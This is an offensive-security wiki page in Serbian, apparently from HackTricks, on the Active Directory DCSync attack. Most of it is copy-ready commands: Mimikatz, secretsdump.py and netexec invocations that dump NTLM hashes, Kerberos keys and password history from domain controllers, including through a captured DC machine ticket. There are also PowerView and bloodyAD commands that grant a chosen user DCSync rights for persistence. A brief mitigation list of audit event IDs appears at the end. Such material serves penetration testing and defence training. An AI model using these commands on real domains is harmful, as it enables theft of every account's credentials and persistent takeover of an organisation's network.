# DCSync

{{#include ../../banners/hacktricks-training.md}}

## DCSync

Дозвола **DCSync** подразумева следеће дозволе над самим доменом: **DS-Replication-Get-Changes**, **Replicating Directory Changes All** и **Replicating Directory Changes In Filtered Set**.<sup>[[3]](#references)</sup>

**Важне напомене о DCSync-у:**

- **DCSync напад опонаша понашање контролера домена и тражи од других контролера домена да реплицирају информације** помоћу удаљеног протокола услуге репликације директоријума (MS-DRSR). Пошто је MS-DRSR важећа и неопходна функција услуге Active Directory, није могуће искључити је или онемогућити.
- Подразумевано, само групе **Domain Admins, Enterprise Admins, Administrators и Domain Controllers** имају потребне привилегије.
- У пракси, за **пуни DCSync** потребне су дозволе **`DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`** над контекстом именовања домена. `DS-Replication-Get-Changes-In-Filtered-Set` се често делегира заједно са њима, али је сама по себи релевантнија за синхронизацију **поверљивих атрибута / атрибута које филтрира RODC** (на пример, тајни подаци у старом стилу LAPS-а) него за потпуно преузимање krbtgt-а.<sup>[[2]](#references)</sup>
- Ако су лозинке налога сачуване уз реверзибилно шифровање, Mimikatz нуди опцију за приказивање лозинке у отвореном тексту.

### <span class="translation-source-anchor" id="enumeration"></span>Enumeracija

Проверите ко има ове дозволе помоћу алатке `powerview`:

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}
```

Ако желите да се усредсредите на **неподразумеване принципале** који имају DCSync права, изузмите уграђене групе које могу да врше репликацију и проверите само неочекиване носиоце дозвола:

```powershell
$domainDN = "DC=dollarcorp,DC=moneycorp,DC=local"
$default = "Domain Controllers|Enterprise Domain Controllers|Domain Admins|Enterprise Admins|Administrators"
Get-ObjectAcl -DistinguishedName $domainDN -ResolveGUIDs |
  Where-Object {
    $_.ObjectType -match 'replication-get' -or
    $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl'
  } |
  Where-Object { $_.IdentityReference -notmatch $default } |
  Select-Object IdentityReference,ObjectType,ActiveDirectoryRights
```

### <span class="translation-source-anchor" id="exploit-locally"></span>Локално искоришћавање

```bash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\krbtgt"'
```

### <span class="translation-source-anchor" id="exploit-remotely"></span>Удаљено искоришћавање

```bash
secretsdump.py -just-dc <user>:<password>@<ipaddress> -outputfile dcsync_hashes
[-just-dc-user <USERNAME>] #To get only of that user
[-ldapfilter '(adminCount=1)'] #Or scope the dump to objects matching an LDAP filter
[-just-dc-ntlm] #Only NTLM material, faster/cleaner when you don't need Kerberos keys
[-pwd-last-set] #To see when each account's password was last changed
[-user-status] #Show if the account is enabled/disabled while dumping
[-history] #To dump password history, may be helpful for offline password cracking
```

Практични примери са ограниченим опсегом:<sup>[[1]](#references)</sup>

```bash
# Only the krbtgt account
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Only privileged objects selected through LDAP
secretsdump.py -just-dc-ntlm -ldapfilter '(adminCount=1)' <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Add metadata and password history for cracking/reuse analysis
secretsdump.py -just-dc-ntlm -history -pwd-last-set -user-status <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

### <span class="translation-source-anchor" id="dcsync-using-a-captured-dc-machine-tgt-ccache"></span>DCSync помоћу ухваћеног TGT-а машине DC-а (ccache)

Приликом анализе услуге на контролеру домена, разликујте њен локални идентитет услуге од мрежног идентитета. [Microsoft наводи](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/configure-windows-service-accounts-and-permissions) да виртуелни налози услуга SQL Server-а (`NT SERVICE\...`) приступају мрежним ресурсима као налог рачунара домаћина. На контролеру домена то може учинити налог машине DC-а релевантним при провери права репликације, али само присуство на услузи не доказује да је могуће извезти TGT машине нити да постоји употребљива аутентификација за DCSync. Пре него што ово сматрате могућим путем, проверите стварни идентитет услуге, контекст одлазне аутентификације, доступну улазницу или акредитиве и ефективна права репликације.

У сценаријима режима извоза са неограниченом делегацијом можете ухватити TGT машине контролера домена (нпр. `DC1$@DOMAIN` за `krbtgt@DOMAIN`). Затим можете да употребите тај ccache за аутентификацију као DC и извршите DCSync без лозинке.<sup>[[5]](#references)</sup>

```bash
# Generate a krb5.conf for the realm (helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# netexec helper using KRB5CCNAME
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Or Impacket with Kerberos from ccache
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Napomene za rad:

- **Impacket-ов Kerberos пут најпре приступа SMB-у** , пре позива DRSUAPI-ја. Ако је у окружењу омогућена **провера ваљаности циљног имена SPN-а**, потпуно преузимање може да не успе уз `Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user`.
- У том случају затражите **`cifs/<dc>`** улазницу услуге за циљни DC или употребите **`-just-dc-user`** као резервну опцију за налог који вам је одмах потребан.
- Kada imate samo niža prava za replikaciju, sinhronizacija u stilu LDAP/DirSync i dalje može da otkrije atribute **poverljive** ili **filtrirane za RODC** (na primer, zastareli `ms-Mcs-AdmPwd`) bez potpune replikacije krbtgt.<sup>[[2]](#references)</sup>

`-just-dc` generiše 3 datoteke:

- jednu sa **NTLM heševima**
- jednu sa **Kerberos ključevima**
- jednu sa lozinkama u čistom tekstu iz NTDS-a za sve naloge za koje je omogućeno [**reverzibilno šifrovanje**](https://docs.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/store-passwords-using-reversible-encryption). Korisnike sa reverzibilnim šifrovanjem možete pronaći pomoću

  ```bash
  Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontrol
  ```

### <span class="translation-source-anchor" id="persistence"></span>Перзистентност

Ako ste administrator domena, pomoću PowerView-a možete da dodelite ove dozvole bilo kom korisniku:<sup>[[3]](#references)</sup>

```bash
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName username -Rights DCSync -Verbose
```

Operateri na Linuxu mogu isto da urade pomoću alata `bloodyAD`:

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' add dcsync <TRUSTEE>
```

Zatim možete da **proverite da li su korisniku ispravno dodeljene** 3 privilegije tako što ćete ih potražiti u izlazu naredbe (trebalo bi da vidite nazive privilegija u polju „ObjectType“):

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{$_.IdentityReference -match "student114"}
```

### <span class="translation-source-anchor" id="mitigation"></span>Ублажавање ризика

- Bezbednosni događaj ID 4662 (pravilo nadzora za objekat mora biti omogućeno) – Izvršena je operacija nad objektom<sup>[[4]](#references)</sup>
- Bezbednosni događaj ID 5136 (pravilo nadzora za objekat mora biti omogućeno) – Izmenjen je objekat usluge direktorijuma
- Bezbednosni događaj ID 4670 (pravilo nadzora za objekat mora biti omogućeno) – Promenjene su dozvole za objekat
- AD ACL Scanner – Kreirajte i uporedite izveštaje o ACL-ovima. [https://github.com/canix1/ADACLScanner](https://github.com/canix1/ADACLScanner)

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Impacket – dnevnik promena](https://github.com/fortra/impacket/blob/master/ChangeLog.md)
- [2] [DirSync: korišćenje prava Replication Get-Changes i Get-Changes-In-Filtered-Set](https://simondotsh.com/infosec/2022/07/11/dirsync.html)
- [3] [DCSync: izdvajanje heševa lozinki sa kontrolera domena](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/dump-password-hashes-from-domain-controller-with-dcsync)
- [4] [DCSync](https://yojimbosecurity.ninja/dcsync/)
- [5] [HTB: Delegate — akreditivi iz SYSVOL-a → ciljano Kerberoast napadanje → neograničena delegacija → DCSync do administratora domena](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)

{{#include ../../banners/hacktricks-training.md}}
